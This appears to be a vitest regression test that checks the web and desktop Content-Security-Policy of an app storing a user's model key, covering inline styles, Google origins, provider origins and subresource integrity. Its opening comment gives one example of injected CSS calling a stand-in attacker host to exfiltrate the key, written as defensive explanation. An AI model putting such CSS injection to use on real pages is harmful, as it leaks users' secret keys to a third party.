/* CSP regression guard. The app holds a BYO model key in browser storage, so the
   Content-Security-Policy is a real security control, not boilerplate — and the
   web (nginx) and desktop (Tauri) policies have to agree on it. The shipped
   loophole this locks shut: `style-src` must NOT carry 'unsafe-inline'. It was
   never load-bearing — MEW ships one extracted stylesheet and zero inline
   <style>/style="" strings, and React's style={{…}} props are CSSOM writes
   (element.style.x = y) that style-src does not govern — so its only effect was
   to permit injected inline CSS (e.g. `background-image: url(https://attacker/?k=…)`
   to exfiltrate the key). These assertions read the two policy files directly
   (a mock can't catch a hand-edit that re-adds it) and, when a production build
   is present, confirm the bundle really has no inline styles to need it. */

import { readFileSync, existsSync } from 'node:fs'
import { fileURLToPath } from 'node:url'
import { dirname, resolve } from 'node:path'
import { afterEach, describe, expect, it, vi } from 'vitest'
import { REMOTE_OFFERS, REMOTE_ORIGIN } from '../model/contract'
import { DEFAULT_SETTINGS } from '../../domain/types'
import { effectiveBrain, WEB_ORIGINS } from '../brain/sidecar'

afterEach(() => vi.unstubAllGlobals())

const here = dirname(fileURLToPath(import.meta.url)) // app/src/adapters/__tests__
const APP = resolve(here, '../../..') //                app/
const REPO = resolve(APP, '..') //                      repo root

const NGINX_CONF = resolve(APP, 'docker/security-headers.conf')
const TAURI_CONF = resolve(REPO, 'desktop/src-tauri/tauri.conf.json')
const DIST_HTML = resolve(APP, 'dist/index.html')

/** Pull the CSP string out of the nginx `add_header Content-Security-Policy "…"`. */
function webCsp(): string {
  const conf = readFileSync(NGINX_CONF, 'utf8')
  const m = conf.match(/add_header\s+Content-Security-Policy\s+"([^"]+)"/i)
  if (!m) throw new Error('no Content-Security-Policy add_header in security-headers.conf')
  return m[1]
}

/** The desktop CSP is the typed `app.security.csp` field of tauri.conf.json. */
function desktopCsp(): string {
  const conf = JSON.parse(readFileSync(TAURI_CONF, 'utf8')) as {
    app?: { security?: { csp?: string } }
  }
  const csp = conf.app?.security?.csp
  if (!csp) throw new Error('no app.security.csp in tauri.conf.json')
  return csp
}

/** Isolate one directive (e.g. "style-src") from a CSP string. */
function directive(csp: string, name: string): string {
  const found = csp
    .split(';')
    .map((d) => d.trim())
    .find((d) => d === name || d.startsWith(name + ' '))
  if (!found) throw new Error(`directive ${name} missing from CSP: ${csp}`)
  return found
}

/** The one cross-origin origin MEW's web policy admits for code/styles: Google
    Identity Services. The desktop admits none (SEC 3). */
const GIS_ORIGIN = 'https://accounts.google.com'

/** A directive with one source taken out. */
const withoutSource = (dir: string, source: string) =>
  dir
    .split(/\s+/)
    .filter((t) => t !== source)
    .join(' ')

const POLICIES: ReadonlyArray<[string, () => string]> = [
  ['web (security-headers.conf)', webCsp],
  ['desktop (tauri.conf.json)', desktopCsp],
]

describe('CSP — style-src is tight (no unsafe-inline)', () => {
  it.each(POLICIES)('%s declares a style-src', (_label, csp) => {
    expect(directive(csp(), 'style-src')).toMatch(/^style-src\b/)
  })

  it.each(POLICIES)("%s keeps style-src 'self'", (_label, csp) => {
    expect(directive(csp(), 'style-src')).toContain("'self'")
  })

  it.each(POLICIES)("%s has NO 'unsafe-inline' in style-src", (_label, csp) => {
    // the regression that matters: re-opening CSS-based key exfiltration.
    expect(directive(csp(), 'style-src')).not.toContain("'unsafe-inline'")
  })

  it.each(POLICIES)("%s has no 'unsafe-inline' or 'unsafe-eval' anywhere", (_label, csp) => {
    expect(csp()).not.toContain("'unsafe-inline'")
    expect(csp()).not.toContain("'unsafe-eval'")
  })

  it('the desktop style-src is the web one without the GIS origin only the web loads', () => {
    expect(directive(desktopCsp(), 'style-src')).toBe(
      withoutSource(directive(webCsp(), 'style-src'), GIS_ORIGIN)
    )
  })

  it('the web build still allows the GIS origin its styles need (accounts.google.com)', () => {
    expect(directive(webCsp(), 'style-src')).toContain(GIS_ORIGIN)
  })
})

/* SEC 3 (security audit minor 4): the desktop never loads Google's script. GIS
   loads only when !isTauri() (adapters/calendar/google.ts); the desktop signs in
   through the system browser and a loopback, and reads the calendar from the
   Calendar API alone. With withGlobalTauri on, any script that ran in the
   webview would reach every command, so the desktop policy admits no Google
   origin for code, styles or images, loads no frame from anywhere (the app
   draws none), and connects to Google's Calendar API and nothing else of
   Google's. The web policy keeps what Google sign-in needs there. */
describe('CSP — the desktop names no Google origin', () => {
  const GOOGLE = /https?:\/\/[^\s;]*(google|gstatic)[^\s;]*/gi

  it('the desktop policy names no Google origin: code, styles and images are its own, frames are none, and it connects to the Calendar API only', () => {
    const desktop = desktopCsp()
    for (const name of ['script-src', 'style-src', 'img-src'])
      expect(directive(desktop, name).match(GOOGLE)).toBeNull()
    /* frame-src 'none', so frames do not fall back to default-src 'self' */
    expect(directive(desktop, 'frame-src')).toBe("frame-src 'none'")
    expect(desktop.match(GOOGLE)).toEqual(['https://www.googleapis.com'])
    expect(directive(desktop, 'connect-src')).toContain('https://www.googleapis.com')
  })

  it('the web policy keeps Google sign-in: script, style, frame and connect name accounts.google.com', () => {
    const web = webCsp()
    for (const name of ['script-src', 'style-src', 'frame-src', 'connect-src'])
      expect(directive(web, name)).toContain(GIS_ORIGIN)
    expect(directive(web, 'img-src')).toContain('https://*.gstatic.com')
  })
})

/* FIX (task 192): each build reaches every model provider Settings offers. The list
   comes from the code that offers them: Settings draws its remote choice from
   REMOTE_OFFERS, and its local choice reaches the default Ollama URL. A provider
   added there and not to a policy fails here. The web and desktop connect-src
   differ only in the origins named below, each with its reason. */
describe('CSP — connect-src reaches every provider Settings offers', () => {
  const sources = (csp: string) => directive(csp, 'connect-src').split(/\s+/).slice(1)
  const OFFERED = [
    ...REMOTE_OFFERS.map(({ id }) => REMOTE_ORIGIN[id]),
    new URL(DEFAULT_SETTINGS.ollamaUrl).origin,
  ]

  it.each(POLICIES)('%s admits the origin of every provider Settings offers', (_label, csp) => {
    expect(OFFERED.filter((origin) => !sources(csp()).includes(origin))).toEqual([])
  })

  it('Settings draws its remote choice from that list, with no provider written inline', () => {
    const page = readFileSync(resolve(APP, 'src/ui/pages/SettingsPage.tsx'), 'utf8')
    expect(page).toContain('options={REMOTE_OFFERS.map(')
    expect(page).not.toMatch(/\{ id: '(anthropic|openai)', label:/)
  })

  const WEB_ONLY: Record<string, string> = {
    [GIS_ORIGIN]: 'Google sign-in on the web; the desktop signs in through the system browser',
  }
  const DESKTOP_ONLY: Record<string, string> = {
    'http://localhost:3131': 'a local brain serve on its default port',
    'http://127.0.0.1:3131': 'the same serve by its loopback address',
    'http://127.0.0.1:*': 'the brain sidecar, on a port chosen fresh each launch',
  }

  it('the web and desktop connect-src differ only where named', () => {
    const web = sources(webCsp())
    const desktop = sources(desktopCsp())
    expect(web.filter((source) => !desktop.includes(source))).toEqual(Object.keys(WEB_ONLY))
    expect(desktop.filter((source) => !web.includes(source))).toEqual(Object.keys(DESKTOP_ONLY))
  })

  it('the Brain row agrees with every web connect-src origin, in both directions', () => {
    vi.stubGlobal('location', { origin: 'https://mew.example' })
    const offers = (brainUrl: string) =>
      effectiveBrain({ brainEnabled: true, brainUrl, brainToken: '' }, false).on
    const allowed = sources(webCsp()).filter((source) => source.startsWith('http'))
    expect(WEB_ORIGINS).toEqual(allowed)
    const known = [
      ...new Set([
        ...allowed,
        'https://api.anthropic.com',
        'https://api.openai.com',
        'https://www.googleapis.com',
        'https://accounts.google.com',
        'http://localhost:11434',
        'http://127.0.0.1:11434',
        'http://localhost:3131',
        'https://elsewhere.example',
      ]),
    ]
    for (const origin of known) expect(offers(origin), origin).toBe(allowed.includes(origin))

    expect(offers('https://mew.example/brain'), "connect-src 'self'").toBe(true)
    expect(offers('https://elsewhere.example/brain')).toBe(false)
  })
})

/* The premise that lets 'unsafe-inline' go: the production bundle carries no
   inline styles. Asserted only when a build exists, so a developer running
   `pnpm test` on a clean tree is not forced to build first.

   In CI that silence was a hole: the `unit` job had no build step, so these two
   describes skipped on every PR and the built-bundle checks never actually ran
   — on an app whose premise is that keys never leave the device. CI now builds
   before it tests, and the tripwire below makes a missing build FAIL rather
   than skip, so removing that step can never quietly re-open this. */
describe('CSP — the built bundle is really being checked', () => {
  it('CI has a build to check: dist/index.html exists', () => {
    /* local runs without a build stay quiet; CI must have one */
    if (process.env.CI) expect(existsSync(DIST_HTML)).toBe(true)
  })
})

describe.skipIf(!existsSync(DIST_HTML))('CSP — built bundle has no inline styles', () => {
  const html = existsSync(DIST_HTML) ? readFileSync(DIST_HTML, 'utf8') : ''

  it("links an external stylesheet (style-src 'self' covers it)", () => {
    expect(html).toMatch(/<link[^>]+rel="stylesheet"[^>]*>/i)
  })

  it('has no inline <style> block on the shell', () => {
    expect(html).not.toMatch(/<style[\s>]/i)
  })

  it('has no inline style="" attribute on the shell', () => {
    expect(html).not.toMatch(/\bstyle\s*=\s*"/i)
  })
})

/* ── SRI decision guard (follow-up to mew-archive#198; ARCHITECTURE §8 + D11) ─
   Subresource Integrity was deliberately NOT adopted: the self-hosted bundle is
   same-origin + Vite content-hashed (integrity-by-name), and the only cross-origin
   script — Google Identity Services — rotates with no stable hash and is injected
   at runtime, so it can't be pinned. That makes the CSP allowlist the real control.
   These assertions lock the invariant the decision rests on, so a future change
   can't quietly invalidate it: the executable scripts/styles a page can load must
   stay '(self)' + at most the one audited GIS origin (any *other* cross-origin
   script origin is exactly the mutable asset SRI exists to protect — its arrival
   should fail loudly and re-open the SRI question), and the built shell must emit
   only same-origin resource tags (no static cross-origin <script>/<link> that SRI
   should have guarded). If a future asset breaks either invariant, revisit D11. */

/** Cross-origin tokens in a directive: anything that isn't a keyword/'self'/scheme. */
function crossOriginSources(dir: string): string[] {
  return dir
    .split(/\s+/)
    .slice(1) // drop the directive name
    .filter((t) => /^https?:\/\//i.test(t)) // explicit http(s) origins only
}

describe('CSP — SRI decision invariant (script/style stay self + audited GIS only)', () => {
  it('web script-src admits no cross-origin source beyond GIS', () => {
    expect(crossOriginSources(directive(webCsp(), 'script-src'))).toEqual([GIS_ORIGIN])
  })

  it('web style-src admits no cross-origin source beyond GIS', () => {
    expect(crossOriginSources(directive(webCsp(), 'style-src'))).toEqual([GIS_ORIGIN])
  })

  it('desktop script-src and style-src admit no cross-origin source at all', () => {
    expect(crossOriginSources(directive(desktopCsp(), 'script-src'))).toEqual([])
    expect(crossOriginSources(directive(desktopCsp(), 'style-src'))).toEqual([])
  })

  it.each(POLICIES)(
    '%s never allows arbitrary code via wildcard/blob/data in script-src',
    (_label, csp) => {
      const dir = directive(csp(), 'script-src')
      expect(dir).not.toMatch(/\*/) // no host wildcard
      expect(dir).not.toContain('blob:')
      expect(dir).not.toContain('data:')
    }
  )

  it('the desktop script-src is the web one without the GIS origin only the web loads', () => {
    expect(directive(desktopCsp(), 'script-src')).toBe(
      withoutSource(directive(webCsp(), 'script-src'), GIS_ORIGIN)
    )
  })
})

/* The flip side of "no SRI": prove there's nothing for SRI to have protected — the
   built shell loads scripts/styles only from its own origin (relative or root-
   rooted URLs), so the content-hashed filename is the integrity story. The lone
   cross-origin script (GIS) is injected at runtime, so it legitimately never
   appears as a static tag here. Skips cleanly when dist/ is absent (clean tree). */
describe.skipIf(!existsSync(DIST_HTML))(
  'SRI decision — built shell loads only same-origin code/styles',
  () => {
    const html = existsSync(DIST_HTML) ? readFileSync(DIST_HTML, 'utf8') : ''

    /** Same-origin = relative or root-relative; an absolute http(s) URL is cross-origin. */
    const isSameOrigin = (url: string) => !/^https?:\/\//i.test(url) && !url.startsWith('//')

    it('every <script src> on the shell is same-origin', () => {
      const srcs = [...html.matchAll(/<script\b[^>]*\bsrc\s*=\s*"([^"]+)"/gi)].map((m) => m[1])
      for (const src of srcs)
        expect(isSameOrigin(src), `cross-origin script tag: ${src}`).toBe(true)
    })

    it('every <link rel="stylesheet" href> on the shell is same-origin', () => {
      const links = [...html.matchAll(/<link\b[^>]*\brel="stylesheet"[^>]*>/gi)].map((m) => m[0])
      for (const tag of links) {
        const href = tag.match(/\bhref\s*=\s*"([^"]+)"/i)?.[1] ?? ''
        expect(isSameOrigin(href), `cross-origin stylesheet tag: ${href}`).toBe(true)
      }
    })
  }
)
